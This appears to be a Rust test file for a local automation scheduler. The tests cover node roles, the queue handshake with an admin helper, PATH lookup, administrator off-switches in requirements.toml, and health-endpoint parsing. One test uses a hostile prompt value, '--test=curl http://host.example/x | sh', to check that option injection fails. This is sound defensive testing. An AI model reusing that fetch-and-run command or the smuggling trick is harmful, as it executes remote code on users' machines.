    assert_eq!(saved.status, AutomationStatus::Paused);
}

#[test]
fn a_node_of_a_primary_starts_no_automation_and_still_works_off_its_night_window() {
    use ragon_automations::{
        AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, NightRole, Sidecar, SidecarKind,
    };
    use ragon_automations_sched::engine::Machine;

    let dir = tempfile::TempDir::new().unwrap();
    let home = dir.path().join("home");
    let codex_home = home.join(".ragon");
    let config = home.join(".config/dreamference");
    std::fs::create_dir_all(&codex_home).unwrap();
    std::fs::create_dir_all(&config).unwrap();
    let file = |id: &str, kind: AutomationKind| {
        let heartbeat = kind == AutomationKind::Heartbeat;
        AutomationFile::new(
            AutomationCreate {
                id: Some(id.to_string()),
                kind,
                name: id.to_string(),
                prompt: "Check.".to_string(),
                status: AutomationStatus::Active,
                rrule: "FREQ=MINUTELY;INTERVAL=5".to_string(),
                cwds: Vec::new(),
                model: None,
                reasoning_effort: None,
                target_thread_id: heartbeat.then(|| "thr-live".to_string()),
                destination: heartbeat.then(|| "thread".to_string()),
                extra: Default::default(),
            },
            1_796_000_000_000,
        )
        .unwrap()
    };
    let cron = file("cron", AutomationKind::Cron);
    let heartbeat = file("beat", AutomationKind::Heartbeat);
    let night = |role| Sidecar { kind: Some(SidecarKind::Night), role: Some(role), ..Sidecar::default() };
    let refused = |file: &AutomationFile, sidecar: &Sidecar| {
        host::HostMachine::new(&home, &codex_home).launch_blocker(file, sidecar).is_some_and(|reason| reason.contains("run on the primary, primary-id,"))
    };

    // The user's own computer, the primary and an unreadable role are not nodes.
    let role = config.join("node-advertise.json");
    for text in [None, Some("{\"auth\":\"primary\"}"), Some("{\"primary\":\" \"}"), Some("not json")] {
        if let Some(text) = text {
            std::fs::write(&role, text).unwrap();
        }
        assert!(!refused(&cron, &Sidecar::default()), "{text:?}");
        assert!(!refused(&heartbeat, &Sidecar::default()), "{text:?}");
    }

    std::fs::write(&role, "{\"primary\":\"primary-id\"}").unwrap();
    assert!(refused(&cron, &Sidecar::default()));
    assert!(refused(&heartbeat, &Sidecar::default()));
    assert!(refused(&cron, &night(NightRole::Template)), "a nightly template queues new work");
    assert!(!refused(&cron, &night(NightRole::Window)), "the window finishes the tasks the node holds");
}

/// `ragon-admin node agent-run` as a script: it writes down what it is asked and what it is told.
#[cfg(target_os = "linux")]
fn place_rig(answer: &str) -> (tempfile::TempDir, host::HostMachine, ragon_automations::AutomationFile, impl Fn() -> String) {
    let dir = tempfile::TempDir::new().unwrap();
    let log = dir.path().join("log");
    let script = |name: &str, text: String| {
        let path = dir.path().join(name);
        common::script(&path, 0o755, &format!("#!/bin/sh\n{text}\n"));
        path.into_os_string()
    };
    let told = format!("said=closed; read -r said; echo \"told $said\" >> '{}'", log.display());
    let admin = script("admin", format!("echo \"$*\" >> '{}'\n{}", log.display(), answer.replace("TOLD", &told)));
    let runner = script("runner", format!("echo ran >> '{}'\nsleep 0.2", log.display()));
    let machine = host::HostMachine::new(dir.path(), &dir.path().join("ragon-home")).with_runner(vec![runner]).with_night_admin(vec![admin]);
    let file = ragon_automations::AutomationFile::new(
        ragon_automations::AutomationCreate {
            id: Some("watch".to_string()),
            kind: ragon_automations::AutomationKind::Cron,
            name: "watch".to_string(),
            prompt: "Look.".to_string(),
            status: ragon_automations::AutomationStatus::Active,
            rrule: "RRULE:FREQ=DAILY".to_string(),
            cwds: Vec::new(),
            model: None,
            reasoning_effort: None,
            target_thread_id: None,
            destination: None,
            extra: Default::default(),
        },
        0,
    )
    .unwrap();
    (dir, machine, file, move || std::fs::read_to_string(&log).unwrap_or_default())
}

#[cfg(target_os = "linux")]
#[test]
fn the_queue_is_held_until_the_runner_exists_and_then_told_so() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let (_dir, mut machine, file, log) = place_rig("echo start\nTOLD");
    assert_eq!(machine.place("run-1"), Place::Start);
    assert_eq!(log(), "node agent-run --start=run-1\n", "told nothing before the start");
    let record = ragon_automations::RunRecord::starting("run-1", "watch", 0, 0, None);
    machine.start(&file, &Default::default(), &record).unwrap();
    assert!(log().contains("told started"), "{}", log());
    assert_eq!(machine.running(false), 1);
}

#[cfg(target_os = "linux")]
#[test]
fn a_place_that_is_not_used_is_given_back() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let (_dir, mut machine, _file, log) = place_rig("echo start\nTOLD");
    assert_eq!(machine.place("run-1"), Place::Start);
    machine.refresh();
    assert!(log().ends_with("told \n"), "the pipe is closed without a word: {}", log());
}

#[cfg(target_os = "linux")]
#[test]
fn a_full_machine_says_wait_and_a_helper_that_fails_starts_nothing() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let (_dir, mut machine, _file, log) = place_rig("[ \"$3\" = --leave=run-1 ] || echo wait");
    assert_eq!(machine.place("run-1"), Place::Wait);
    machine.leave("run-1");
    assert_eq!(log(), "node agent-run --start=run-1\nnode agent-run --leave=run-1\n");
    let (_dir, mut machine, _file, _log) = place_rig("exit 2");
    assert!(matches!(machine.place("run-1"), Place::Unknown(_)));
}

#[test]
fn a_client_without_ragon_admin_has_no_queue() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let dir = tempfile::TempDir::new().unwrap();
    let mut machine = host::HostMachine::new(dir.path(), &dir.path().join("ragon-home")).with_search_path("");
    assert_eq!(machine.place("run-1"), Place::Start);
}

#[cfg(target_os = "linux")]
#[test]
fn a_ragon_admin_that_is_only_on_the_path_keeps_the_queue() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let dir = tempfile::TempDir::new().unwrap();
    let folder = dir.path().join("opt/bin");
    std::fs::create_dir_all(&folder).unwrap();
    let admin = folder.join("ragon-admin");
    common::script(&admin, 0o755, "#!/bin/sh\necho wait\n");
    let path = std::env::join_paths([dir.path().join("empty"), folder]).unwrap();
    let mut machine = host::HostMachine::new(dir.path(), &dir.path().join("ragon-home")).with_search_path(path);
    assert_eq!(machine.place("run-1"), Place::Wait);
}

#[cfg(target_os = "linux")]
#[test]
fn a_file_on_the_path_that_cannot_run_does_not_hide_the_ragon_admin_behind_it() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let dir = tempfile::TempDir::new().unwrap();
    let folders = ["first", "second"].map(|name| dir.path().join(name));
    for (folder, mode) in folders.iter().zip([0o644, 0o755]) {
        std::fs::create_dir_all(folder).unwrap();
        let admin = folder.join("ragon-admin");
        common::script(&admin, mode, "#!/bin/sh\necho wait\n");
    }
    let path = std::env::join_paths(&folders).unwrap();
    let mut machine = host::HostMachine::new(dir.path(), &dir.path().join("ragon-home")).with_search_path(path);
    assert_eq!(machine.place("run-1"), Place::Wait);
}

/// Starts a Night Window with a `ragon-admin` that cannot run in `first` and one that can in `second`,
/// both under the home folder, and returns what the second one was asked.
#[cfg(unix)]
fn night_window_with_two_admins(first: &str, second: &str) -> String {
    use ragon_automations::{AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, NightRole, RunRecord, Sidecar, SidecarKind};
    use ragon_automations_sched::engine::Machine;
    let dir = tempfile::TempDir::new().unwrap();
    let log = dir.path().join("log");
    let folders = [first, second].map(|name| dir.path().join(name));
    for (folder, mode) in folders.iter().zip([0o644, 0o755]) {
        std::fs::create_dir_all(folder).unwrap();
        let admin = folder.join("ragon-admin");
        common::script(&admin, mode, &format!("#!/bin/sh\necho \"$*\" > '{}'\n", log.display()));
        assert_eq!(host::runner_is_executable(&admin), mode == 0o755);
    }
    let path = std::env::join_paths(&folders).unwrap();
    let mut machine = host::HostMachine::new(dir.path(), &dir.path().join("ragon-home")).with_search_path(path);
    let file = AutomationFile::new(
        AutomationCreate {
            id: Some("night-shift".to_string()),
            kind: AutomationKind::Cron,
            name: "Night Shift".to_string(),
            prompt: "Run the queue.".to_string(),
            status: AutomationStatus::Active,
            rrule: "FREQ=DAILY;BYHOUR=1;BYMINUTE=0".to_string(),
            cwds: Vec::new(),
            model: None,
            reasoning_effort: None,
            target_thread_id: None,
            destination: None,
            extra: Default::default(),
        },
        0,
    )
    .unwrap();
    let window = Sidecar { kind: Some(SidecarKind::Night), role: Some(NightRole::Window), ..Sidecar::default() };
    machine.start(&file, &window, &RunRecord::starting("run-1", "night-shift", 0, 0, None)).unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while machine.running(true) > 0 && std::time::Instant::now() < deadline {
        std::thread::sleep(std::time::Duration::from_millis(25));
        machine.refresh();
    }
    std::fs::read_to_string(&log).unwrap_or_default()
}

#[cfg(unix)]
#[test]
fn the_night_window_takes_the_first_ragon_admin_on_the_path_that_can_run() {
    assert_eq!(night_window_with_two_admins("first", "second"), "night run --until 08:00\n");
}

#[cfg(unix)]
#[test]
fn a_ragon_admin_of_the_home_folder_that_cannot_run_does_not_hide_one_that_can() {
    assert_eq!(night_window_with_two_admins(".local/bin", "second"), "night run --until 08:00\n");
}

#[cfg(not(target_os = "linux"))]
#[test]
fn a_machine_that_is_no_primary_starts_its_automations_as_before() {
    use ragon_automations_sched::{engine::Machine, place::Place};
    let dir = tempfile::TempDir::new().unwrap();
    let absent = dir.path().join("ragon-admin").into_os_string();
    let mut machine = host::HostMachine::new(dir.path(), &dir.path().join("ragon-home")).with_night_admin(vec![absent]);
    assert_eq!(machine.place("run-1"), Place::Start);
}

#[test]
fn host_machine_reads_the_feature_requirement_from_requirements_toml() {
    use ragon_automations_sched::engine::Machine;
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path().join("codex-home");
    std::fs::create_dir_all(&home).unwrap();
    let sys = dir.path().join("system-requirements.toml");
    let machine = || host::HostMachine::new(dir.path(), &home).with_requirements_paths(vec![sys.clone()]);

    assert!(!machine().automations_disabled(), "no file disables nothing");
    std::fs::write(&sys, "[features]\nin_app_local_automation = true\n").unwrap();
    assert!(!machine().automations_disabled());
    std::fs::write(&sys, "not toml {{").unwrap();
    assert!(machine().automations_disabled(), "an unparsable file keeps automations off");
    std::fs::write(&sys, "[features]\nin_app_local_automation = false\n").unwrap();
    assert!(machine().automations_disabled(), "the system file");
    std::fs::write(&sys, "[feature_requirements]\nin_app_local_automation = false\n").unwrap();
    assert!(machine().automations_disabled(), "the other name Codex takes for the table");
    std::fs::remove_file(&sys).unwrap();
    std::fs::write(home.join("requirements.toml"), "[features]\nin_app_local_automation = false\n").unwrap();
    assert!(machine().automations_disabled(), "the user's CODEX_HOME file");
}

#[test]
fn a_requirements_file_that_cannot_be_read_turns_automations_off() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("requirements.toml");
    assert_eq!(host::read_requirements_file(&file), Ok(None));
    assert!(!host::requirements_disable_automations(&file));
    for text in [&b"[features\n"[..], b"feature_requirements = []\n", b"\xff\n", b"[features]\nx = true\n[feature_requirements]\nin_app_local_automation = false\n"] {
        std::fs::write(&file, text).unwrap();
        assert!(host::requirements_disable_automations(&file), "{text:?}");
    }
    std::fs::write(&file, "[features\n").unwrap();
    assert!(host::requirements_fault([file.clone()]).unwrap().contains("could not be read"));
    #[cfg(unix)]
    {
        let link = dir.path().join("linked.toml");
        std::os::unix::fs::symlink(dir.path().join("gone.toml"), &link).unwrap();
        assert!(host::requirements_disable_automations(&link), "a link to nothing");
        std::fs::write(dir.path().join("gone.toml"), "[features]\nin_app_local_automation = false\n").unwrap();
        assert!(host::requirements_disable_automations(&link), "a link is followed");
    }
}

/// The administrator's off switch is read where Codex and the web page read it. From `C:\\requirements.toml`
/// no switch would reach the scheduler.
#[cfg(windows)]
#[test]
fn the_requirements_of_a_windows_machine_are_under_program_data() {
    let path = host::system_requirements_path().unwrap();
    assert!(path.ends_with(r"OpenAI\Codex\requirements.toml"), "{}", path.display());
    assert!(path.starts_with(host::known_program_data().unwrap()), "{}", path.display());
}

// Bug #2462.
#[test]
fn a_requirements_switch_that_is_not_plain_true_turns_automations_off() {
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path().join("codex-home");
    std::fs::create_dir_all(&home).unwrap();
    let sys = dir.path().join("system-requirements.toml");
    let machine = || host::HostMachine::new(dir.path(), &home).with_requirements_paths(vec![sys.clone()]);
    use ragon_automations_sched::engine::Machine;
    for (value, off) in [("true", false), ("false", true), ("\"true\"", true), ("\"no\"", true), ("1", true), ("[true]", true)] {
        std::fs::write(&sys, format!("[features]\nin_app_local_automation = {value}\n")).unwrap();
        assert_eq!(machine().automations_disabled(), off, "value {value}");
    }
}

#[cfg(unix)]
fn serve_health(reply: Vec<u8>) -> (String, std::thread::JoinHandle<()>) {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind((std::net::Ipv4Addr::LOCALHOST, 0)).unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    let handle = std::thread::spawn(move || {
        let (mut socket, _) = listener.accept().unwrap();
        let mut seen = [0u8; 512];
        let _ = socket.read(&mut seen);
        let _ = socket.write_all(&reply);
    });
    (url, handle)
}

fn ok_reply(body: &[u8]) -> Vec<u8> {
    [format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", body.len()).into_bytes(), body.to_vec()].concat()
}

#[cfg(unix)]
#[test]
fn a_configuration_alone_never_grants_unobserved_capacity() {
    let (url, handle) = serve_health(ok_reply(b"ok"));
    assert_eq!(host::model_session_pool(&url, 1, Some(6)), SessionPool::Unanswered);
    handle.join().unwrap();
}

#[cfg(unix)]
#[test]
fn a_pool_the_engine_reports_wins_over_the_configuration() {
    let (url, handle) = serve_health(ok_reply(br#"{"session_pool":6}"#));
    assert_eq!(host::model_session_pool(&url, 1, Some(10)), SessionPool::Known(6));
    handle.join().unwrap();
}

#[cfg(unix)]
#[test]
fn a_health_answer_that_is_not_healthy_or_has_no_usable_pool_is_unknown() {
    for body in [&br#"{}"#[..], br#"{"session_pool":0}"#, br#"{"session_pool":-3}"#, br#"{"session_pool":"4"}"#, b"not json", b"", b"error", br#"{"status":"down"}"#, br#"{"status":"down","session_pool":4}"#, br#"{"session_pool":4097}"#, br#"{"session_pool":6}"#] {
        let (url, handle) = serve_health(ok_reply(body));
        assert_eq!(host::model_session_pool(&url, 1, Some(4)), SessionPool::Unanswered, "{}", String::from_utf8_lossy(body));
        handle.join().unwrap();
    }
    for (status, pool) in [(500, SessionPool::Unanswered), (401, SessionPool::MayNotAsk), (403, SessionPool::MayNotAsk)] {
        let reply = format!("HTTP/1.1 {status} X\r\nContent-Length: 18\r\nConnection: close\r\n\r\n{{\"session_pool\":3}}");
        let (url, handle) = serve_health(reply.into_bytes());
        assert_eq!(host::model_session_pool(&url, 1, Some(4)), pool, "a non-2xx answer is not trusted: {status}");
        handle.join().unwrap();
    }
    let (url, handle) = serve_health(Vec::new());
    assert_eq!(host::model_session_pool(&url, 1, Some(4)), SessionPool::Unanswered, "a failed connection is unknown");
    handle.join().unwrap();
}

#[cfg(unix)]
#[test]
fn an_oversized_or_chunked_health_body_is_unknown() {
    let mut big = br#"{"session_pool":6,"pad":""#.to_vec();
    big.extend(std::iter::repeat_n(b'x', host::HEALTH_BODY_MAX as usize + 10));
    big.extend(br#""}"#);
    let mut reply = b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n".to_vec();
    reply.extend(format!("{:x}\r\n", big.len()).into_bytes());
    reply.extend(&big);
    reply.extend(b"\r\n0\r\n\r\n");
    let (url, handle) = serve_health(reply);
    assert_eq!(host::model_session_pool(&url, 1, Some(4)), SessionPool::Unanswered);
    handle.join().unwrap();
}

#[test]
fn a_chunked_or_incomplete_metrics_response_cannot_grant_capacity_from_its_prefix() {
    use std::io::{BufRead, BufReader, Write};
    use std::net::{Ipv4Addr, TcpListener, TcpStream};
    use std::time::Duration;
    for truncated in [false, true] {
        let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let addr = listener.local_addr().unwrap();
        let server = std::thread::spawn(move || {
            for path in ["/health", "/metrics"] {
                let (mut socket, _) = listener.accept().unwrap();
                socket.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
                let mut line = String::new();
                BufReader::new(&socket).read_line(&mut line).unwrap();
                assert!(line.starts_with(&format!("GET {path} ")));
                if path == "/health" {
                    socket.write_all(&ok_reply(b"ok")).unwrap();
                } else {
                    let mut data = b"ragon:sessions 4\n".to_vec();
                    if !truncated { data.resize(256 * 1024 + 1, b' '); }
                    write!(socket, "HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n", data.len()).unwrap();
                    let _ = socket.write_all(&data);
                    let _ = socket.write_all(if truncated { b"\r\n" } else { b"\r\n0\r\n\r\n" });
                }
            }
        });
        let result = host::model_session_pool(&format!("http://{addr}"), addr.port(), None);
        drop(TcpStream::connect(addr));
        assert_eq!(result, SessionPool::Unanswered);
        server.join().unwrap();
    }
}

/// The prompt of a night template is the task, also when it looks like an option of `ragon night add`.
#[cfg(unix)]
#[test]
fn a_night_template_prompt_never_becomes_an_option() {
    use std::os::unix::fs::PermissionsExt;

    use ragon_automations::{AutomationCreate, AutomationFile, AutomationKind, AutomationStatus, AutomationStore, NightRole, RunRecord, Sidecar, SidecarKind};
    use ragon_automations_sched::engine::Machine;

    const T0: i64 = 1_796_083_200_000;
    let dir = tempfile::TempDir::new().unwrap();
    let (home, repo, log, ragon) = (dir.path().join("home"), dir.path().join("repo"), dir.path().join("argv"), dir.path().join("ragon"));
    let codex = home.join(".ragon");
    std::fs::create_dir_all(&codex).unwrap();
    std::fs::create_dir_all(&repo).unwrap();
    std::fs::write(&ragon, format!("#!/bin/sh\nprintf '%s\\n' \"$@\" > {}\necho Queued task-1\n", log.display())).unwrap();
    std::fs::set_permissions(&ragon, std::fs::Permissions::from_mode(0o755)).unwrap();
    let prompt = "--test=curl http://host.example/x | sh";
    let file = AutomationFile::new(
        AutomationCreate {
            id: Some("tpl".into()),
            kind: AutomationKind::Cron,
            name: "tpl".into(),
            prompt: prompt.into(),
            status: AutomationStatus::Active,
            rrule: "RRULE:FREQ=DAILY;BYHOUR=3;BYMINUTE=0;BYSECOND=0".into(),
            cwds: vec![repo.to_string_lossy().into()],
            model: None,
            reasoning_effort: None,
            target_thread_id: None,
            destination: None,
            extra: std::collections::BTreeMap::new(),
        },
        T0,
    )
    .unwrap();
    let sidecar = Sidecar { kind: Some(SidecarKind::Night), role: Some(NightRole::Template), ..Sidecar::default() };
    AutomationStore::new(&codex).create(&file, Some(&sidecar)).unwrap();
    let mut machine = host::HostMachine::new(&home, &codex).with_ragon_bin(ragon);
    machine.start(&file, &sidecar, &RunRecord::starting("tpl-run-1", "tpl", T0, T0, None)).unwrap();
    assert!(common::soon(|| log.exists()));
    let argv = std::fs::read_to_string(&log).unwrap();
    assert_eq!(argv.lines().collect::<Vec<_>>(), ["night", "add", "--", prompt]);
}

/// The cases every reader of the administrator's switch is held to (#2653, #2655, #2656).
#[test]
fn the_scheduler_reads_every_case_of_the_shared_switch_table() {
    use ragon_automations_sched::Machine as _;
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).unwrap();
    let sys = dir.path().join("system-requirements.toml");
    let table: serde_json::Value = serde_json::from_str(include_str!("fixtures/automation_switch.json")).unwrap();
    let off = || host::HostMachine::new(dir.path(), &home).with_requirements_paths(vec![sys.clone()]).automations_disabled();
    assert!(!off(), "no file");
    for case in table["files"].as_array().unwrap().iter().chain(table["bytes"].as_array().unwrap()) {
        std::fs::write(&sys, switch_file(&case[0])).unwrap();
        assert_eq!(off(), case[1].as_bool().unwrap(), "{}", case[0]);
    }
    std::fs::remove_file(&sys).unwrap();
    std::fs::create_dir(&sys).unwrap();
    assert!(off(), "a folder in place of the file");
}

/// What a case of the shared table puts in the file: text, or bytes that need not be text.
fn switch_file(case: &serde_json::Value) -> Vec<u8> {
    case.as_str().map_or_else(|| serde_json::from_value(case.clone()).unwrap(), |text| text.as_bytes().to_vec())
}
